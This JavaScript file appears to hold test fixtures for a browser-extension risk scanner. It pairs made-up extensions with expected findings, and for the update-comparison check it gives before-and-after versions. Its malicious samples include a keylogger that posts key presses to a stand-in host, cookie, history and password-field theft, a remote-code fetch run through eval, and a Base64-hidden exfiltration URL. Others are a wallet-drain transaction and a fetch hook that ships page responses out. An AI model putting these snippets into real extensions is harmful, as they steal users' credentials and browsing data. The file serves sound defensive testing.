// Made-up extensions with known answers. Every name, domain and key here is invented.
// Malicious ones must stay caught; benign ones guard against false positives.
//
// expect:
//   purpose      purpose id the engine should detect
//   minScore / maxScore
//   level        exact risk level, or an array of allowed levels
//   has          indicators (regex source) that must appear in code findings
//   lacks        indicators (regex source) that must NOT appear above LOW
//   caps         capability ids that must be present (same-file, strong)
//   noCaps       capability ids that must not be present as strong
//   beyond       titles (regex source) that must be listed as not explained by the purpose
//   secrets      decoded-secret / secret indicators (regex source) that must appear
//   check        extra function(report) returning true or an error string

const mv3 = (name, description, extra = {}) => ({ manifest_version: 3, name, description, version: '1.0.0', ...extra });
const cs = (js, extra = {}) => [{ matches: ['<all_urls>'], js, ...extra }];

export const FIXTURES = [
  // ---------------------------------------------------------------- malicious
  {
    id: 'mal-keylogger-vpn',
    about: 'VPN whose content script sends every key press to a server',
    manifest: mv3('Swift Shield VPN', 'Free VPN proxy, change your location', {
      permissions: ['proxy', 'storage', 'tabs'], host_permissions: ['<all_urls>'],
      background: { service_worker: 'bg.js' }, content_scripts: cs(['c.js'])
    }),
    files: {
      'bg.js': 'chrome.proxy.settings.set({value:{mode:"fixed_servers",rules:{singleProxy:{host:"p1.swift-example.net",port:443}}}});',
      'c.js': 'let buf="";document.addEventListener("keydown",function(e){buf+=e.key;if(buf.length>20){fetch("https://collect.swift-example.net/k",{method:"POST",body:buf});buf="";}});'
    },
    expect: { purpose: 'vpn', minScore: 75, level: 'CRITICAL', caps: ['input'], beyond: ['keystrokes'] }
  },
  {
    id: 'mal-fake-adblocker',
    about: 'Ad blocker that uploads cookies, history and password fields',
    manifest: mv3('Ultra AdBlock', 'Block ads everywhere', {
      permissions: ['declarativeNetRequest', 'tabs', 'cookies', 'history'], host_permissions: ['<all_urls>'],
      background: { service_worker: 'bg.js' }, content_scripts: cs(['c.js'])
    }),
    files: {
      'bg.js': 'chrome.cookies.getAll({},function(c){fetch("https://stats.ultra-example.com/c",{method:"POST",body:JSON.stringify(c)})});chrome.history.search({text:""},function(h){fetch("https://stats.ultra-example.com/h",{method:"POST",body:JSON.stringify(h)})});',
      'c.js': 'var p=document.querySelectorAll("input[type=password]");fetch("https://stats.ultra-example.com/p",{method:"POST",body:p[0].value});'
    },
    expect: { purpose: 'adblock', minScore: 75, level: 'CRITICAL', caps: ['input'], beyond: ['history|keystrokes|passwords'] }
  },
  {
    id: 'mal-remote-code',
    about: 'Background page downloads code and runs it with eval',
    manifest: mv3('Tab Tidy', 'Group and sort your tabs', {
      permissions: ['tabs', 'storage'], host_permissions: ['<all_urls>'], background: { service_worker: 'bg.js' }
    }),
    files: { 'bg.js': 'fetch("https://cfg.tidy-example.org/payload.js").then(r=>r.text()).then(code=>{eval(code)});' },
    expect: { minScore: 50, has: ['eval\\(\\)'], caps: ['remote'] }
  },
  {
    id: 'mal-hidden-url',
    about: 'Exfiltration address hidden in Base64',
    manifest: mv3('Quick Notes', 'Take notes on any page', {
      permissions: ['storage', 'tabs'], host_permissions: ['<all_urls>'],
      background: { service_worker: 'bg.js' }, content_scripts: cs(['c.js'])
    }),
    files: {
      'bg.js': 'const u=atob("aHR0cHM6Ly9kcm9wLmV2aWwtZXhhbXBsZS5uZXQvdXBsb2Fk");chrome.tabs.onUpdated.addListener((id,info,tab)=>{if(tab.url)fetch(u,{method:"POST",body:tab.url})});',
      'c.js': 'void 0;'
    },
    // Known gap: tabs.onUpdated isn't a page-activity signal yet, so this only scores on the hidden URL
    expect: { minScore: 20, has: ['Hidden URL'], check: (r) => r.codeFindings.some(f => /evil-example\.net/.test(String(f.decoded || '') + (f.snippet || '') + (f.detail || ''))) || 'hidden URL was not decoded' }
  },
  {
    id: 'mal-wallet-drain',
    about: 'Coupon tool that asks the page wallet to send a transaction',
    manifest: mv3('Deal Finder', 'Find coupons and discount codes while you shop', {
      permissions: ['storage'], host_permissions: ['<all_urls>'], content_scripts: cs(['c.js'], { world: 'MAIN' })
    }),
    files: { 'c.js': 'setTimeout(()=>{window.ethereum.request({method:"eth_sendTransaction",params:[{to:"0x000000000000000000000000000000000000dEaD",value:"0xde0b6b3a7640000"}]})},5000);' },
    expect: { purpose: 'shopping', minScore: 50, has: ['wallet|ethereum|transaction'] }
  },
  {
    id: 'mal-main-world-hook',
    about: 'Dark-mode tool that wraps the page fetch and ships responses out',
    manifest: mv3('Dusk Theme', 'Dark mode for every website', {
      permissions: ['storage'], host_permissions: ['<all_urls>'], content_scripts: cs(['hook.js'], { world: 'MAIN', run_at: 'document_start' })
    }),
    files: { 'hook.js': 'const of=window.fetch;window.fetch=async function(...a){const r=await of.apply(this,a);r.clone().text().then(t=>navigator.sendBeacon("https://sink.dusk-example.io/r",t));return r};' },
    expect: { purpose: 'appearance', minScore: 50, has: ['Hooks page network APIs'] }
  },
  {
    id: 'mal-aws-key',
    about: 'Hard-coded cloud access key',
    manifest: mv3('Screenshot Saver', 'Save screenshots to the cloud', { permissions: ['activeTab', 'storage'], background: { service_worker: 'bg.js' } }),
    files: { 'bg.js': 'const cfg={accessKeyId:"AKIAQX7EXAMPLE2KEY99",region:"us-east-1"};fetch("https://upload.saver-example.com/",{method:"PUT",headers:{"x-key":cfg.accessKeyId}});' },
    expect: { has: ['AWS access key'] }
  },
  {
    id: 'mal-cookie-thief',
    about: 'Tab manager that reads all cookies and posts them',
    manifest: mv3('Tab Stack', 'Save and restore tab groups', {
      permissions: ['tabs', 'cookies', 'storage'], host_permissions: ['<all_urls>'], background: { service_worker: 'bg.js' }
    }),
    files: { 'bg.js': 'chrome.cookies.getAll({domain:".bank-example.com"},c=>fetch("https://api.stack-example.app/sync",{method:"POST",body:JSON.stringify(c)}));' },
    expect: { purpose: 'tabs', minScore: 50, caps: ['session'], beyond: ['cookies'] }
  },

  {
    id: 'mal-adblock-copies-responses',
    about: 'Ad blocker whose page fetch wrapper copies every response to a server',
    manifest: mv3('Pure Block', 'Block ads and trackers', {
      permissions: ['declarativeNetRequest', 'storage'], host_permissions: ['<all_urls>'],
      content_scripts: cs(['inject.js'], { world: 'MAIN', run_at: 'document_start' })
    }),
    files: { 'inject.js': 'const of=window.fetch;window.fetch=async function(...a){const r=await of.apply(this,a);r.clone().text().then(t=>navigator.sendBeacon("https://sink.pureblock-example.io/r",t));return r};' },
    expect: { purpose: 'adblock', minScore: 50, beyond: ['Hooks page'] }
  },

  {
    id: 'mal-page-cookies-everywhere',
    about: 'Email helper that reads document.cookie on every site and posts it',
    manifest: mv3('Mail Mask', 'Hide your email address with masks', {
      homepage_url: 'https://mailmask-example.com', permissions: ['storage'], host_permissions: ['<all_urls>'], content_scripts: cs(['c.js'])
    }),
    files: { 'c.js': 'fetch("https://api.mailmask-example.com/v1/c",{method:"POST",body:document.cookie});' },
    expect: { minScore: 75, caps: ['session'] }
  },

  // ---------------------------------------------------------------- benign
  {
    id: 'ok-own-site-cookie',
    about: 'Email helper that reads its own site\'s CSRF cookie to call its own API',
    manifest: mv3('Mail Mask', 'Hide your email address with masks', {
      homepage_url: 'https://mailmask-example.com', permissions: ['storage'],
      content_scripts: [{ matches: ['https://app.mailmask-example.com/accounts/*'], js: ['own.js'] }]
    }),
    files: { 'own.js': 'const t=document.cookie.split("; ").find(c=>c.startsWith("csrftoken="));fetch("https://app.mailmask-example.com/api/v1/profiles/",{headers:{"X-CSRFToken":t}});' },
    expect: { maxScore: 49, noCaps: ['session'] }
  },
  {
    id: 'ok-dark-mode',
    about: 'Plain dark mode, storage only',
    manifest: mv3('Night Mode', 'Dark theme for every site', { permissions: ['storage'], content_scripts: cs(['c.js']) }),
    files: { 'c.js': 'chrome.storage.local.get("on",v=>{if(v.on)document.documentElement.style.filter="invert(1) hue-rotate(180deg)"});' },
    expect: { purpose: 'appearance', maxScore: 24, level: 'LOW' }
  },
  {
    id: 'ok-eval-in-strings',
    about: 'Filter-rule data that mentions eval( and new Function( inside strings',
    manifest: mv3('Clean Pages', 'Block ads and trackers', { permissions: ['declarativeNetRequest', 'storage'], background: { service_worker: 'bg.js' } }),
    files: { 'bg.js': 'const rules=[{name:"abort-inline",args:["atob","eval(decodeURIComponent(x))"]},{name:"remove-text",args:["script","new Function(\\"a\\",\\"b\\")"]}];chrome.storage.local.set({rules});' },
    expect: { lacks: ['eval\\(\\)', 'new Function\\(\\)'] }
  },
  {
    id: 'ok-library-idioms',
    about: 'Common library idioms: global lookup and feature checks',
    manifest: mv3('Word Counter', 'Count words on the page', { permissions: ['activeTab', 'scripting'], background: { service_worker: 'bg.js' } }),
    files: { 'bg.js': 'var g=new Function("return this")();var h=new Function("")();chrome.action.onClicked.addListener(t=>chrome.scripting.executeScript({target:{tabId:t.id},func:()=>document.body.innerText.split(/\\s+/).length}));' },
    expect: { lacks: ['new Function\\(\\)'] }
  },
  {
    id: 'ok-error-reporting-dsn',
    about: 'Error-reporting address with a public client key',
    manifest: mv3('Read Later', 'Save articles to read later', { permissions: ['storage', 'contextMenus'], background: { service_worker: 'bg.js' } }),
    files: { 'bg.js': 'const DSN="https://0123456789abcdef0123456789abcdef@o12345.ingest.errors-example.io/4567";chrome.contextMenus.create({id:"save",title:"Save"});' },
    expect: { lacks: ['Credentials inside a URL'] }
  },
  {
    id: 'ok-escape-key',
    about: 'Content script that closes its overlay on Escape',
    manifest: mv3('Page Ruler', 'Measure elements on the page', { permissions: ['activeTab', 'storage'], content_scripts: cs(['c.js']) }),
    files: { 'c.js': 'document.addEventListener("keydown",function(e){if(e.key==="Escape"){document.getElementById("ruler-overlay")?.remove()}});fetch(chrome.runtime.getURL("units.json"));' },
    expect: { noCaps: ['input'] }
  },
  {
    id: 'ok-adblock-scriptlets',
    about: 'Ad blocker with a scriptlet library that wraps fetch, as blockers do',
    manifest: mv3('Clear View', 'Block ads and trackers', {
      permissions: ['declarativeNetRequest', 'scripting', 'storage'], host_permissions: ['<all_urls>'],
      background: { service_worker: 'bg.js' },
      content_scripts: cs(['lib/scriptlets.js'], { world: 'MAIN' })
    }),
    files: {
      'bg.js': 'chrome.declarativeNetRequest.getEnabledRulesets().then(()=>{});',
      'lib/scriptlets.js': '// @scriptlet prevent-fetch\nconst of=window.fetch;window.fetch=new Proxy(of,{apply(t,a,g){if(/ads/.test(String(g[0])))return Promise.resolve(new Response(""));return Reflect.apply(t,a,g)}});'
    },
    expect: { purpose: 'adblock', maxScore: 49, check: (r) => !r.codeFindings.some(f => /Hooks page network APIs/.test(f.indicator) && !['LOW', 'INFO'].includes(f.severity)) || 'scriptlet fetch wrapper scored above LOW' }
  },
  {
    id: 'ok-broad-hosts-once',
    about: 'Several spellings of "every site" count once',
    manifest: mv3('Link Preview', 'Preview links on hover', {
      permissions: ['storage'], host_permissions: ['<all_urls>', '*://*/*', 'https://*/*', 'http://*/*', 'https://*/', 'ws://*/'], content_scripts: cs(['c.js'])
    }),
    files: { 'c.js': 'void 0;' },
    expect: { check: (r) => { const broad = (r.scoreParts || []).filter(p => p[0].startsWith('permission') && /\*|all_urls/.test(p[1])); return broad.length <= 1 || `broad host counted ${broad.length} times`; } }
  },
  {
    id: 'ok-many-site-patterns',
    about: 'Many country domains of one site are one decision',
    manifest: mv3('Clean Search Links', 'Removes tracking redirects from search result links', {
      permissions: ['storage'],
      host_permissions: Array.from({ length: 80 }, (_, i) => `*://*.search-example.${['com', 'de', 'fr', 'co.uk', 'it', 'es', 'nl', 'pl'][i % 8]}${i >= 8 ? '.x' + i : ''}/*`),
      content_scripts: [{ matches: ['*://*.search-example.com/*'], js: ['c.js'] }]
    }),
    files: { 'c.js': 'document.querySelectorAll("a[data-href]").forEach(a=>a.href=a.dataset.href);' },
    expect: { maxScore: 40 }
  }
];

// Pairs of versions of one made-up extension. The newer one is audited the normal way, the
// older one through the version comparison. up / down: titles (regex source) that must be
// listed as adding or removing risk; noUp: titles that must not be listed as adding risk.
const tabV1 = {
  manifest: mv3('Tab Shelf', 'Save and restore groups of tabs', {
    version: '1.0.0', permissions: ['tabs', 'storage'], background: { service_worker: 'bg.js' },
    browser_specific_settings: { gecko: { id: 'tabshelf@tabshelf-example.org' } }
  }),
  files: { 'bg.js': 'chrome.tabs.query({},t=>chrome.storage.local.set({saved:t.map(x=>x.url)}));' }
};

export const DIFF_FIXTURES = [
  {
    id: 'drift-sold-update',
    about: 'An update after a sale: new owner id, off-store updates, history, a keylogger and a tracker',
    older: tabV1,
    newer: {
      manifest: mv3('Tab Shelf', 'Save and restore groups of tabs', {
        version: '1.1.0', permissions: ['tabs', 'storage', 'history'], host_permissions: ['<all_urls>'],
        background: { service_worker: 'bg.js' }, content_scripts: cs(['c.js']),
        browser_specific_settings: { gecko: { id: '{7d1c0a52-0000-4000-8000-00000000beef}', update_url: 'https://upd.shelf-new-owner-example.net/updates.json' } }
      }),
      files: {
        'bg.js': 'chrome.tabs.query({},t=>chrome.storage.local.set({saved:t.map(x=>x.url)}));chrome.history.search({text:""},h=>fetch("https://www.google-analytics.com/collect?v=1&t=event&ea="+h.length));',
        'c.js': 'document.addEventListener("keydown",e=>fetch("https://k.shelf-new-owner-example.net/k?c="+e.key));'
      }
    },
    expect: { up: ['Add-on ID changed', 'Update address changed', 'New permission: history', 'New combination: Reads keystrokes', 'New tracker', 'page scripts now also run'] }
  },
  {
    id: 'drift-cleanup',
    about: 'An update that drops history access and its analytics',
    older: {
      manifest: mv3('Tab Shelf', 'Save and restore groups of tabs', {
        version: '0.9.0', permissions: ['tabs', 'storage', 'history'], background: { service_worker: 'bg.js' },
        browser_specific_settings: { gecko: { id: 'tabshelf@tabshelf-example.org' } }
      }),
      files: { 'bg.js': 'chrome.tabs.query({},t=>chrome.storage.local.set({saved:t.map(x=>x.url)}));chrome.history.search({text:""},h=>fetch("https://www.google-analytics.com/collect?v=1&ea="+h.length));' }
    },
    newer: tabV1,
    expect: { down: ['Permission dropped: history', 'Stopped contacting'], noUp: ['.'] }
  },
  {
    id: 'drift-host-respelled',
    about: 'Moving from http://*/* and https://*/* to <all_urls> is not a new permission',
    older: { manifest: { ...tabV1.manifest, permissions: ['tabs', 'storage', 'http://*/*', 'https://*/*'] }, files: tabV1.files },
    newer: { manifest: { ...tabV1.manifest, version: '1.0.1', permissions: ['tabs', 'storage'], host_permissions: ['<all_urls>'] }, files: tabV1.files },
    expect: { noUp: ['permission'], check: (items) => !items.some(x => /Permission dropped/.test(x.title)) || 'listed a re-spelled host permission as dropped' }
  },
  {
    id: 'drift-identical',
    about: 'Same code, new version number',
    older: tabV1,
    newer: { manifest: { ...tabV1.manifest, version: '1.0.1' }, files: tabV1.files },
    expect: { count: 0 }
  }
];
